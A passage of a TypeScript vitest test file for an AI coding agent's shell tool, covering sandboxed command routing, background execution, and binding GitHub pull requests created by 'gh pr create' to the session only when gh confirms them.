/**
 * @license
 * Copyright 2025 Google LLC
 * SPDX-License-Identifier: Apache-2.0
 */

import * as launcher from '../utils/execution-launcher.js';
import { goalTurnContext } from '../goals/goal-turn-context.js';
import { shellResultText } from '../utils/shell-result.js';
import type { AnsiOutput } from '../utils/terminalSerializer.js';
import {
  vi,
  describe,
  it,
  expect,
  beforeAll,
  afterAll,
  beforeEach,
  afterEach,
  onTestFinished,
  type Mock,
} from 'vitest';

const mockShellExecutionService = vi.hoisted(() => vi.fn());
const mockExecuteSandbox = vi.hoisted(() => vi.fn());
vi.mock('../sandbox/execute-sandbox.js', () => ({
  executeSandbox: mockExecuteSandbox,
}));
vi.mock('../sandbox/runtime-shell-policy.js', () => ({
  assertShellSandboxCwd: vi.fn(),
}));
const mockExecFile = vi.hoisted(() => vi.fn());
const mockDebugLogger = vi.hoisted(() => ({
  debug: vi.fn(),
  warn: vi.fn(),
}));
vi.mock('node:child_process', async (importOriginal) => ({
  // Only execFile is stubbed: the attribution helpers consume it for their
  // post-commit git probes. execFileSync, spawn, exec, ... stay original.
  ...(await importOriginal<typeof import('node:child_process')>()),
  execFile: (...args: unknown[]) => mockExecFile(...args),
}));
vi.mock('../services/shellExecutionService.js', () => ({
  ShellExecutionService: { execute: mockShellExecutionService },
  isSignalTermination: (signal: number | NodeJS.Signals | null) =>
    signal !== null && signal !== 0,
  getShellAbortReasonKind: (reason: unknown) =>
    typeof reason === 'object' &&
    reason !== null &&
    'kind' in reason &&
    reason.kind === 'background'
      ? 'background'
      : 'cancel',
}));
vi.mock('../utils/debugLogger.js', () => ({
  createDebugLogger: vi.fn(() => mockDebugLogger),
}));
vi.mock('fs');
vi.mock('os');
vi.mock('crypto', async (importOriginal) => ({
  ...(await importOriginal<typeof import('node:crypto')>()),
  randomBytes: vi.fn(),
}));
vi.mock('../services/session-pr-service.js', async (importOriginal) => ({
  ...(await importOriginal<
    typeof import('../services/session-pr-service.js')
  >()),
  upsertSessionPrs: vi.fn(),
}));
vi.mock('../utils/github-prs.js', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../utils/github-prs.js')>()),
  fetchAttributionRepoKeys: vi.fn(),
  fetchCurrentBranchName: vi.fn(),
  fetchCurrentBranchPullRequest: vi.fn(),
  fetchPullRequestsForHead: vi.fn(),
}));

import { isCommandAllowed, stripShellWrapper } from '../utils/shell-utils.js';
import { SshExecutionEnvironment } from '../services/ssh-execution-environment.js';
import {
  SHELL_LEFTOVERS_STOPPED_NOTICE,
  SHELL_PR_BINDING_DIRECTORY_NOTICE,
  SHELL_RECORD_ARTIFACT_REMINDER,
  ShellTool,
  type ShellToolInvocation,
  type ShellToolParams,
} from './shell.js';
import { detectBlockedSleepPattern } from './shell.js';
import { ToolNames } from './tool-names.js';
import { upsertSessionPrs } from '../services/session-pr-service.js';
import {
  fetchAttributionRepoKeys,
  fetchCurrentBranchName,
  fetchCurrentBranchPullRequest,
  fetchPullRequestsForHead,
} from '../utils/github-prs.js';
import { ApprovalMode, type Config } from '../config/config.js';
import {
  ToolConfirmationOutcome,
  type ToolExecuteConfirmationDetails,
  type ToolInvocation,
  type ToolResult,
} from './tools.js';
import {
  type ShellExecutionResult,
  type ShellOutputEvent,
  type ShellRawCaptureSink,
} from '../services/shellExecutionService.js';
import * as fs from 'node:fs';
import { mkdtemp, rm } from 'node:fs/promises';
import * as os from 'node:os';
import * as crypto from 'node:crypto';
import path from 'node:path';
import * as workspaceContextUtils from '../utils/workspaceContext.js';
import { ToolErrorType } from './tool-error.js';
import { runWithToolCallSource } from '../code-mode/tool-call-runtime.js';
import { OUTPUT_UPDATE_INTERVAL_MS, parseNumstat } from './shell.js';
import { createMockWorkspaceContext } from '../test-utils/mockWorkspaceContext.js';
import { assertShellSandboxCwd } from '../sandbox/runtime-shell-policy.js';
import { PermissionManager } from '../permissions/permission-manager.js';
import {
  injectPermissionRulesIfMissing,
  persistPermissionOutcome,
} from '../core/permission-helpers.js';
import { CommitAttributionService } from '../services/commitAttribution.js';

interface ShellToolParameterJsonSchema {
  properties: {
    command: { description: string };
    timeout: { type: string; minimum: number; maximum: number };
  };
}

function getCommandParameterDescription(shellTool: ShellTool): string {
  return (shellTool.schema.parametersJsonSchema as ShellToolParameterJsonSchema)
    .properties.command.description;
}

/** The post-promote hooks a foreground run hands to the service. */
type PostPromote = {
  onData?: (event: { type: string; chunk: unknown }) => void;
  onSettle?: (info: {
    exitCode: number | null;
    signal: number | NodeJS.Signals | null;
    error?: Error;
    endTime: number;
  }) => void;
};

/** A one-line, unstyled AnsiOutput frame. */
function ansiChunk(text: string): AnsiOutput {
  const style = { bold: false, italic: false, dim: false, underline: false };
  return [[{ text, ...style, inverse: false, fg: '', bg: '' }]];
}

/** A settled execution result; `rawOutput` mirrors `output` unless overridden. */
function shellResult(
  overrides: Partial<ShellExecutionResult> = {},
): ShellExecutionResult {
  return {
    rawOutput: Buffer.from(overrides.output ?? ''),
    output: '',
    exitCode: 0,
    signal: null,
    error: null,
    aborted: false,
    pid: 12345,
    executionMethod: 'child_process',
    ...overrides,
  };
}

describe('ShellTool', () => {
  let outputDirectory: string;
  let shellTool: ShellTool;
  let mockConfig: Config;
  let mockShellOutputCallback: (event: ShellOutputEvent) => void;
  let resolveExecutionPromise: (result: ShellExecutionResult) => void;
  let mockFileSystemService: {
    readTextFile: ReturnType<typeof vi.fn>;
    writeTextFile: ReturnType<typeof vi.fn>;
  };
  let mockFileHistoryService: {
    trackEdit: ReturnType<typeof vi.fn>;
  };
  let mockFileReadCache: {
    check: ReturnType<typeof vi.fn>;
    recordWrite: ReturnType<typeof vi.fn>;
  };
  /** What `mockConfig.getBackgroundShellRegistry()` returns. */
  let registry: Record<
    | 'register'
    | 'get'
    | 'getAll'
    | 'cancel'
    | 'complete'
    | 'fail'
    | 'registerPendingExitSettler',
    Mock
  > & { hasNotificationCallback: boolean };

  /** The entry the run registered with the background registry. */
  const registeredEntry = () => registry.register.mock.calls[0][0];

  /** Builds an invocation; foreground unless `params` says otherwise. */
  const build = (command: string, params: Partial<ShellToolParams> = {}) =>
    shellTool.build({ command, is_background: false, ...params });

  // Executes with a promote-controller callback, as the interactive UI does
  // (a ShellToolInvocation-only execute() param beyond the shared three).
  const executeWithPromote = (
    invocation: ToolInvocation<ShellToolParams, ToolResult>,
  ) => {
    const setPromoteAc = vi.fn();
    const promise = (invocation as ShellToolInvocation).execute(
      new AbortController().signal,
      undefined,
      {},
      undefined,
      setPromoteAc,
    );
    return { promise, setPromoteAc };
  };

  /** Asserts the spawn call; foreground spawns carry the post-promote options. */
  const expectSpawned = (
    command: unknown,
    { cwd = expect.any(String), background = false } = {},
  ) =>
    expect(mockShellExecutionService).toHaveBeenCalledWith(
      command,
      cwd,
      expect.any(Function),
      expect.any(AbortSignal),
      false,
      expect.objectContaining({}),
      background
        ? { streamStdout: true }
        : expect.objectContaining({ postPromote: expect.any(Object) }),
    );

  /** Asserts none of `mocks` was called. */
  const expectNotCalled = (...mocks: unknown[]) => {
    for (const mock of mocks) expect(mock).not.toHaveBeenCalled();
  };

  /** Asserts `text` contains each of `present` and none of `absent`. */
  const expectText = (
    text: unknown,
    present: string[],
    absent: string[] = [],
  ) => {
    for (const s of present) expect(text).toContain(s);
    for (const s of absent) expect(text).not.toContain(s);
  };

  const setExplicitThreshold = (threshold: number) => {
    (mockConfig.isTruncateToolOutputThresholdExplicit as Mock).mockReturnValue(
      true,
    );
    (mockConfig.getTruncateToolOutputThreshold as Mock).mockReturnValue(
      threshold,
    );
  };

  /** Fakes timers until this test finishes. */
  const fakeTimers = (config?: Parameters<typeof vi.useFakeTimers>[0]) => {
    vi.useFakeTimers(config);
    onTestFinished(() => {
      vi.useRealTimers();
    });
  };

  /** Spies on truncateToolOutput for this test: resolves `result`, or passes content through. */
  const spyTruncation = async (result?: {
    content: string;
    outputFile?: string;
  }) => {
    const truncationModule = await import('./truncation.js');
    const spy = vi.spyOn(truncationModule, 'truncateToolOutput');
    // Restored even when assertions throw, or the spy leaks into later tests.
    onTestFinished(() => {
      spy.mockRestore();
    });
    return result
      ? spy.mockResolvedValue(result)
      : spy.mockImplementation(async (_config, _toolName, content) => ({
          content,
        }));
  };

  /** A minimal AbortSignal stand-in for the stubbed AbortSignal.timeout/any. */
  const fakeSignal = (aborted: boolean, reason?: unknown) =>
    ({
      aborted,
      reason,
      addEventListener: vi.fn(),
      removeEventListener: vi.fn(),
    }) as unknown as AbortSignal;

  /** The combined signal of a foreground run whose timeout fired. */
  const timedOutSignal = () =>
    fakeSignal(true, new DOMException('timed out', 'TimeoutError'));

  // Routes AbortSignal.timeout/any to the given signals until this test ends
  // (even on failure: a patched AbortSignal cascades into unrelated tests).
  const stubAbortSignal = (timeout: unknown, any: unknown = timeout) => {
    const originalAbortSignal = globalThis.AbortSignal;
    vi.stubGlobal('AbortSignal', {
      ...originalAbortSignal,
      timeout: vi.fn().mockReturnValue(timeout),
      any: vi.fn().mockReturnValue(any),
    });
    onTestFinished(() => {
      vi.stubGlobal('AbortSignal', originalAbortSignal);
    });
  };

  beforeAll(async () => {
    const realOs = await vi.importActual<typeof import('node:os')>('node:os');
    outputDirectory = await mkdtemp(
      path.join(realOs.tmpdir(), 'qwen-shell-test-'),
    );
  });

  afterAll(async () => {
    await rm(outputDirectory, { recursive: true, force: true });
  });

  beforeEach(() => {
    vi.clearAllMocks();

    // Default the execFile seam to failure, as real git does against the
    // nonexistent '/test/dir'; attribution-note tests override per subcommand.
    mockExecFile.mockImplementation(
      (
        _file: unknown,
        _args: unknown,
        _options: unknown,
        callback: (error: Error | null, stdout: string, stderr: string) => void,
      ) => {
        queueMicrotask(() =>
          callback(new Error('execFile stubbed: default failure'), '', ''),
        );
        return { on: vi.fn() };
      },
    );

    mockFileSystemService = {
      readTextFile: vi.fn(),
      writeTextFile: vi.fn().mockResolvedValue({}),
    };
    mockFileHistoryService = {
      trackEdit: vi.fn().mockResolvedValue(undefined),
    };
    mockFileReadCache = {
      check: vi.fn().mockReturnValue({
        state: 'fresh',
        entry: {
          lastReadAt: Date.now(),
          lastReadCacheable: true,
        },
      }),
      recordWrite: vi.fn(),
    };
    registry = {
      hasNotificationCallback: true,
      register: vi.fn(),
      get: vi.fn(),
      getAll: vi.fn().mockReturnValue([]),
      cancel: vi.fn(),
      complete: vi.fn(),
      fail: vi.fn(),
      registerPendingExitSettler: vi.fn(
        (_shellId: string, settle: () => void) => {
          let settled = false;
          return () => {
            if (settled) return;
            settled = true;
            settle();
          };
        },
      ),
    };

    mockConfig = {
      getCoreTools: vi.fn().mockReturnValue([]),
      getPermissionsAllow: vi.fn().mockReturnValue([]),
      getPermissionsAsk: vi.fn().mockReturnValue([]),
      getPermissionsDeny: vi.fn().mockReturnValue([]),
      getDisabledTools: vi.fn().mockReturnValue(new Set()),
      getDebugMode: vi.fn().mockReturnValue(false),
      isRecordArtifactEnabled: vi.fn().mockReturnValue(true),
      getTargetDir: vi.fn().mockReturnValue('/test/dir'),
      getSessionId: vi.fn().mockReturnValue('test-session'),
      getWorkspaceContext: vi
        .fn()
        .mockReturnValue(createMockWorkspaceContext('/test/dir')),
      storage: {
        getUserSkillsDirs: vi.fn().mockReturnValue(['/test/dir/.qwen/skills']),
        getProjectTempDir: vi.fn().mockReturnValue(outputDirectory),
        getProjectDir: vi.fn().mockReturnValue('/test/proj'),
        getWorkflowRunsDir: vi.fn().mockReturnValue('/test/proj/workflows'),
      },
      getPlansDir: vi.fn().mockReturnValue('/test/plans'),
      getTruncateToolOutputThreshold: vi.fn().mockReturnValue(0),
      getTruncateToolOutputLines: vi.fn().mockReturnValue(0),
      isTruncateToolOutputThresholdExplicit: vi.fn().mockReturnValue(false),
      getPermissionManager: vi.fn().mockReturnValue(undefined),
      getLlmClient: vi.fn(),
      getFileSystemService: vi.fn().mockReturnValue(mockFileSystemService),
      getFileHistoryService: vi.fn().mockReturnValue(mockFileHistoryService),
      getCommitAttributionService: vi
        .fn()
        .mockReturnValue(new CommitAttributionService()),
      getFileReadCache: vi.fn().mockReturnValue(mockFileReadCache),
      getFileReadCacheDisabled: vi.fn().mockReturnValue(false),
      getModel: vi.fn().mockReturnValue('qwen3-coder-plus'),
      isInteractive: vi.fn().mockReturnValue(true),
      getGitCoAuthor: vi.fn().mockReturnValue({
        commit: true,
        pr: true,
        name: 'Qwen-Coder',
        email: 'qwen-coder@alibabacloud.com',
      }),
      setApprovalMode: vi.fn(),
      getShouldUseNodePtyShell: vi.fn().mockReturnValue(false),
      getShellDefaultTimeoutMs: vi.fn().mockReturnValue(undefined),
      getShellHeartbeatIntervalMs: vi.fn().mockReturnValue(undefined),
      getBackgroundShellRegistry: vi.fn().mockReturnValue(registry),
      getSessionService: vi.fn().mockReturnValue({
        getPrSessionPathForArchiveState: vi
          .fn()
          .mockReturnValue('/test/proj/chats/test-session.pr.json'),
        emitSessionPrBound: vi.fn(),
      }),
    } as unknown as Config;

    // executeBackground writes to disk; stub mkdirSync + createWriteStream.
    // writeFileSync is reset because clearAllMocks keeps a test's throwing impl.
    vi.mocked(fs.mkdirSync).mockReturnValue(undefined);
    vi.mocked(fs.writeFileSync).mockReturnValue(undefined);
    vi.mocked(fs.lstatSync).mockReturnValue({
      isSymbolicLink: () => false,
    } as fs.Stats);
    const fileStat = {
      dev: 1,
      ino: 2,
      isDirectory: () => false,
      isFile: () => true,
    };
    vi.mocked(fs.statSync).mockReturnValue(fileStat as fs.Stats);
    vi.mocked(fs.promises.stat).mockResolvedValue({
      ...fileStat,
      mtimeMs: 1,
      size: 4,
    } as fs.Stats);
    vi.mocked(fs.createWriteStream).mockReturnValue({
      write: vi.fn(),
      end: vi.fn(),
      on: vi.fn(),
      // Both settle paths (promote + executeBackground) wait for
      // `once('finish')` before transitioning the registry; fire it at once so
      // tests don't hang. Ordering-sensitive tests install a deferred stream.
      once: vi.fn((event: string, handler: () => void) => {
        if (event === 'finish') handler();
      }),
    } as unknown as fs.WriteStream);

    vi.mocked(os.platform).mockReturnValue('linux');
    vi.mocked(os.tmpdir).mockReturnValue('/tmp');
    (vi.mocked(crypto.randomBytes) as Mock).mockReturnValue(
      Buffer.from('abcdef', 'hex'),
    );

    shellTool = new ShellTool(mockConfig);

    // Capture the output callback to simulate streaming events from the service
    mockShellExecutionService.mockImplementation((_cmd, _cwd, callback) => {
      mockShellOutputCallback = callback;
      return {
        pid: 12345,
        result: new Promise((resolve) => {
          resolveExecutionPromise = resolve;
        }),
      };
    });
  });

  it('exposes the accepted timeout range in its schema', () => {
    const schema = shellTool.schema
      .parametersJsonSchema as ShellToolParameterJsonSchema;

    expect(schema.properties.timeout).toEqual(
      expect.objectContaining({
        type: 'integer',
        minimum: 1,
        maximum: 600000,
      }),
    );
  });

  describe('internal runtime sandbox routing', () => {
    beforeEach(() => {
      mockConfig.getShellExecutionSandbox = vi.fn().mockReturnValue({
        workspace: '/test/dir',
        installation: '/install',
        state: '/state',
        filesystem: 'workspace-write',
        network: 'closed',
      });
      mockExecuteSandbox.mockResolvedValue({
        pid: 12345,
        result: Promise.resolve({
          ...shellResult({ output: 'confined' }),
          sandboxStatus: { state: 'confirmed', exitCode: 0 },
        }),
      });
    });

    it('rejects a directory the sandbox will not admit at build time', () => {
      vi.mocked(assertShellSandboxCwd).mockImplementationOnce(() => {
        throw new Error('outside');
      });
      expect(() => build('ls', { directory: '/elsewhere' })).toThrow(
        "Directory '/elsewhere' must be an existing directory inside the execution sandbox workspace.",
      );
      expect(assertShellSandboxCwd).toHaveBeenCalledWith(
        mockConfig.getShellExecutionSandbox(),
        '/elsewhere',
      );
    });

    it('runs sed through the backend without host preview or write', async () => {
      const invocation = build("sed -i 's/old/new/' file.txt");
      expect(
        (await invocation.getConfirmationDetails(new AbortController().signal))
          .type,
      ).toBe('exec');
      await invocation.execute(new AbortController().signal);
      expect(mockExecuteSandbox).toHaveBeenCalledOnce();
      expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
      expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      expect(mockShellExecutionService).not.toHaveBeenCalled();
    });

    it('keeps Git/PR metadata subprocesses off the host', async () => {
      const gitSpy = vi.spyOn(
        await import('node:child_process'),
        'execFileSync',
      );
      onTestFinished(() => {
        gitSpy.mockRestore();
      });
      const commands = [
        'git commit -m test',
        'gh pr create --title test --body test',
        'gh pr create --title background --body background',
      ];
      for (const [i, command] of commands.entries()) {
        await build(command, { is_background: i === 2 }).execute(
          new AbortController().signal,
        );
      }
      expect(mockExecuteSandbox).toHaveBeenCalledTimes(3);
      commands.forEach((command, i) =>
        expect(mockExecuteSandbox.mock.calls[i][1].args).toEqual([
          '-c',
          command,
        ]),
      );
      expectNotCalled(gitSpy, mockExecFile, fetchCurrentBranchPullRequest);
    });

    it('routes background execution and closes its stream on setup failure', async () => {
      const destroy = vi.fn();
      vi.mocked(fs.createWriteStream).mockReturnValue({
        on: vi.fn(),
        destroy,
      } as unknown as fs.WriteStream);
      mockExecuteSandbox.mockRejectedValueOnce(
        new Error('sandbox setup failed'),
      );
      await expect(
        build('echo test', { is_background: true }).execute(
          new AbortController().signal,
        ),
      ).rejects.toThrow('sandbox setup failed');
      expect(mockExecuteSandbox.mock.calls[0][4]).toBe(false);
      expect(destroy).toHaveBeenCalledOnce();
      expect(fs.rmSync).toHaveBeenCalledWith(
        expect.stringMatching(/\.output$/),
        {
          force: true,
        },
      );
      expectNotCalled(registry.register, mockShellExecutionService);
    });

    it('uses a conservative permission default without host git probes', async () => {
      expect(await build('git status').getDefaultPermission()).toBe('ask');
    });
  });

  describe('gh pr create binding', () => {
    const fetchCurrentBranchPullRequestMock = vi.mocked(
      fetchCurrentBranchPullRequest,
    );
    const fetchCurrentBranchNameMock = vi.mocked(fetchCurrentBranchName);
    const fetchAttributionRepoKeysMock = vi.mocked(fetchAttributionRepoKeys);
    const fetchPullRequestsForHeadMock = vi.mocked(fetchPullRequestsForHead);
    const upsertSessionPrsMock = vi.mocked(upsertSessionPrs);

    beforeEach(() => {
      // Default identity: fixture URLs belong to `o/r`, the session sits on
      // `main`, and every offered candidate lands as a new binding.
      fetchCurrentBranchNameMock.mockResolvedValue('main');
      fetchAttributionRepoKeysMock.mockResolvedValue({
        resolved: 'github.com/o/r',
      });
      upsertSessionPrsMock.mockImplementation(
        async (_filePath, candidates) => ({
          prs: [],
          added: candidates.map((candidate) => candidate.number),
          alreadyBound: [],
          unresolved: [],
        }),
      );
    });

    /** gh's view of the branch's PR `number` in repo o/r. */
    const branchPr = (number: number, state: 'open' | 'merged' = 'open') => ({
      status: 'pr' as const,
      number,
      url: `https://github.com/o/r/pull/${number}`,
      state,
    });

    /** The branch had no PR before the run; gh resolves PR `number` after it. */
    const mockCreatedPr = (
      number: number,
      pr: { url?: string; headRefName?: string } = {},
    ) =>
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({
          ...branchPr(number),
          headRefName: 'main',
          ...pr,
        });

    const mockCreatedHeadPr = (number: number, headRefName: string) =>
      fetchPullRequestsForHeadMock
        .mockResolvedValueOnce({ status: 'ok', prs: [] })
        .mockResolvedValueOnce({
          status: 'ok',
          prs: [{ ...prRecord(number), state: 'open', headRefName }],
        });

    /** The sidecar record for PR `number` (o/r, open). */
    const prRecord = (number: number) => ({
      number,
      url: `https://github.com/o/r/pull/${number}`,
      state: 'open',
    });

    /** Asserts PR `number` was offered to the active session's sidecar. */
    const expectBound = (number: number) =>
      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats/test-session.pr.json',
        [expect.objectContaining({ number })],
      );

    const sessionServiceMock = () =>
      mockConfig.getSessionService() as unknown as {
        emitSessionPrBound: Mock;
        getSessionLocation: unknown;
        getPrSessionPathForArchiveState: Mock;
      };

    // Runs `command` in `directory` to `output`/`exitCode` (+ `result`
    // overrides); `promote` gets the exposed promote controller before settle.
    async function runShell(
      command: string,
      output: string,
      exitCode = 0,
      {
        directory = '/test/dir',
        result = {},
        promote,
      }: {
        directory?: string;
        result?: Partial<ShellExecutionResult>;
        promote?: (promoteAc: AbortController) => void;
      } = {},
    ): Promise<ToolResult> {
      const callsBefore = mockShellExecutionService.mock.calls.length;
      const invocation = build(command, { directory });
      const { promise: resultPromise, setPromoteAc } = promote
        ? executeWithPromote(invocation)
        : {
            promise: invocation.execute(new AbortController().signal),
            setPromoteAc: undefined,
          };
      // Wait for THIS invocation's spawn: after an earlier runShell,
      // `.toHaveBeenCalled()` is already true, and resolving the stale resolver
      // would orphan the new one (the pre-spawn snapshot yields before the call).
      await vi.waitFor(() =>
        expect(mockShellExecutionService.mock.calls.length).toBeGreaterThan(
          callsBefore,
        ),
      );
      promote?.(setPromoteAc!.mock.calls[0][0] as AbortController);
      resolveExecutionPromise({
        output,
        exitCode,
        aborted: false,
        ...result,
      } as ShellExecutionResult);
      const toolResult = await resultPromise;
      // The binding hook is fire-and-forget; give its async gh attribution a
      // beat so negative assertions cannot pass merely because the hook has
      // not scheduled yet.
      await new Promise((resolve) => setTimeout(resolve, 20));
      return toolResult;
    }

    const PR_77 = 'https://github.com/o/r/pull/77\n';
    const PR_42 = 'https://github.com/o/r/pull/42\n';
    const CREATE_OR_VIEW =
      'gh pr create --fill || gh pr view --json url --jq .url';

    it('writes the PR sidecar when gh attributes the create to the branch PR', async () => {
      // A real create: pre-run snapshot `none`, gh resolves the new PR after.
      mockCreatedPr(77);
      await runShell(
        'gh pr create --title x --body y',
        'noise\nhttps://github.com/o/r/pull/77\n',
      );

      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats/test-session.pr.json',
        [{ ...prRecord(77), source: 'create' }],
      );
      // The daemon never sees the child's sidecar write; the catalog
      // notification is what makes the badge appear.
      expect(sessionServiceMock().emitSessionPrBound).toHaveBeenCalledWith(
        'test-session',
        prRecord(77),
      );
    });

    it('binds the PR gh resolved even when a later echo prints another URL', async () => {
      // A supersede/changelog echo printing a second same-repo URL must not
      // steer the binding: gh's own resolution for the branch wins.
      mockCreatedPr(100);
      await runShell(
        'gh pr create --fill',
        'https://github.com/o/r/pull/100\nsuperseded by https://github.com/o/r/pull/42\n',
      );

      expectBound(100);
    });

    it('does not bind when the create fails without a URL', async () => {
      fetchCurrentBranchPullRequestMock.mockResolvedValue({ status: 'none' });
      await runShell('gh pr create --title x', 'error: not logged in', 1);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('does not bind a non-zero exit even when the output carries a URL', async () => {
      // A compound can exit non-zero after another segment printed a PR URL;
      // only a fully successful run may bind.
      fetchCurrentBranchPullRequestMock.mockResolvedValue(branchPr(1234));
      await runShell(
        'gh pr create --fill; cat notes.txt',
        'https://github.com/o/r/pull/1234\n',
        1,
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('does not bind a URL that gh did not vouch for', async () => {
      // These shapes pass the execution gate, but gh resolves no PR for the
      // branch: nothing was created, whatever same-repo URL the output has.
      fetchCurrentBranchPullRequestMock.mockResolvedValue({ status: 'none' });
      await runShell(
        'gh pr create --fill; cat notes.txt',
        'create failed\nhttps://github.com/o/r/pull/1234\n',
      );
      await runShell(
        'echo "retry: npm test && gh pr create --fill" && cat pr_url.txt',
        PR_42,
      );
      await runShell(
        'echo https://github.com/o/r/pull/42 # && gh pr create',
        PR_42,
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('does not bind when gh resolves a PR whose URL is absent from the output', async () => {
      // `--help` passes the execution gate and gh resolves a new PR after the
      // run, but this run printed no created URL: the output check declines.
      mockCreatedPr(5);
      await runShell('gh pr create --help', 'usage: gh pr create\n');

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: URL absent from the command output',
      );
    });

    it('attributes against the execution directory, not the target dir', async () => {
      // `directory` may point at another registered workspace; attributing the
      // target dir instead would bind nothing (or a wrong-repo PR whose URL
      // happens to appear in the output).
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77, 0, {
        directory: '/test/dir/nested',
      });

      expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
        '/test/dir/nested',
        undefined,
      );
      expectBound(77);
    });

    it('passes inline gh credentials from the command to the verification legs', async () => {
      // Both gh legs must authenticate as the gated create did, or a create
      // with no ambient gh auth silently misses. The record OVERLAYS
      // process.env (it becomes the child's whole env, so a bare record drops
      // PATH/HOME), and the repo-identity leg needs the token too.
      mockCreatedPr(77);
      await runShell('GH_TOKEN=t0ken gh pr create --fill', PR_77);

      const overlayEnv = { ...process.env, GH_TOKEN: 't0ken' };
      expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
        '/test/dir',
        overlayEnv,
      );
      expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
        '/test/dir',
        overlayEnv,
      );
    });

    it('does not bind when gh resolves a merged or closed PR', async () => {
      // The retry shape exits 0 without creating anything and gh resolves the
      // branch's EXISTING merged PR; binding would stamp 'open' over it and
      // move the entry to the tail with a fresh createdAt.
      fetchCurrentBranchPullRequestMock.mockResolvedValue(
        branchPr(42, 'merged'),
      );
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      // A merged PR arrives as `status: 'pr'`; the state is what names it.
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: post-run gh resolution',
        { status: 'pr', state: 'merged' },
      );
    });

    it('does not bind an open PR the branch already had before the run', async () => {
      // The matching pre-run snapshot proves nothing was created; stamping the
      // session as creator would falsify the badge's binding-time order, and
      // at the cap the single candidate would evict a genuine binding.
      fetchCurrentBranchPullRequestMock.mockReset();
      fetchCurrentBranchPullRequestMock.mockResolvedValue(branchPr(42));
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: PR already existed before the run',
        { number: 42 },
      );
    });

    it('does not bind when the pre-run snapshot errored', async () => {
      // An errored pre-run fetch proves nothing; failing open would bind the
      // existing PR once the post-run fetch recovers. The fallback is not Once:
      // declining skips the second fetch, so a Once would leak into later tests.
      fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
        status: 'error',
      });
      fetchCurrentBranchPullRequestMock.mockResolvedValue(branchPr(42));
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: pre-run PR snapshot unavailable',
      );
    });

    it('names the post-run resolution status instead of paraphrasing a cause', async () => {
      // `none` (gh proved the branch has no PR) and `error` (gh could not
      // answer at all) are different facts; the log must not report the first
      // when the second happened.
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ status: 'error' });
      await runShell(CREATE_OR_VIEW, PR_42);
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: post-run gh resolution',
        { status: 'error' },
      );

      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ status: 'none' });
      await runShell(CREATE_OR_VIEW, PR_42);
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: post-run gh resolution',
        { status: 'none' },
      );
    });

    it('re-points both legs at the launch directory when the create targeted it from a non-repo directory', async () => {
      // `cd <scratch-nonrepo> && GH_REPO=o/r gh pr create …`: the derived
      // directory has no git repository, so its snapshot is `error` and both
      // legs fall back to the launch directory — what the parent commit did.
      // The stub order is the call order: scratch pre-run, launch pre-run
      // after re-pointing, launch post-run.
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'error' })
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ ...branchPr(77), headRefName: 'main' });

      await runShell(
        'cd /scratch/norepo && GH_REPO=o/r gh pr create --title t --body b',
        PR_77,
      );

      expectBound(77);
      expect(fetchCurrentBranchNameMock).toHaveBeenCalledWith('/test/dir');
      // GH_REPO is inline env, so the verification legs receive an env
      // overlay rather than `undefined`; assert the launch-directory call.
      expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
        '/test/dir',
        expect.any(Object),
      );
    });

    it('does not re-point a gh error in a real repo', async () => {
      // Only a missing repository justifies the launch fallback. This file
      // auto-mocks fs, so prove git identity through the primitive findGitRoot
      // actually consumes. A gh flake in a real checkout must still hit the
      // errored-snapshot gate, not bind an existing launch-branch PR.
      // findGitRoot resolves before it joins, so the key must be drive-qualified
      // on Windows — path.resolve, not a drive-less path.join.
      vi.mocked(fs.existsSync).mockImplementation(
        (candidate) => candidate === path.resolve('/test/dir', '.git'),
      );
      fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
        status: 'error',
      });
      await runShell('cd nested && gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledTimes(1);
    });

    it('re-points on an explicit --repo flag naming a different repository', async () => {
      // `cd <another-checkout> && gh pr create --repo o/r`: the other checkout
      // resolves to a DIFFERENT repo key, so the flag cannot mean that repo.
      // Attributing there would decline (no PR for its branch), while the
      // parent commit bound the launch repo's PR. With a same-repo flag the
      // resolver would instead keep the worktree (pinned by the quoted-title
      // case).
      // The resolver hands the helper path.resolve(launchDir, target), so the
      // stub key must be derived the same way — a POSIX literal would not match
      // the drive-qualified path on the Windows workspace lane.
      const otherCheckout = path.resolve('/other/checkout');
      fetchAttributionRepoKeysMock.mockImplementation((dir) =>
        dir === otherCheckout
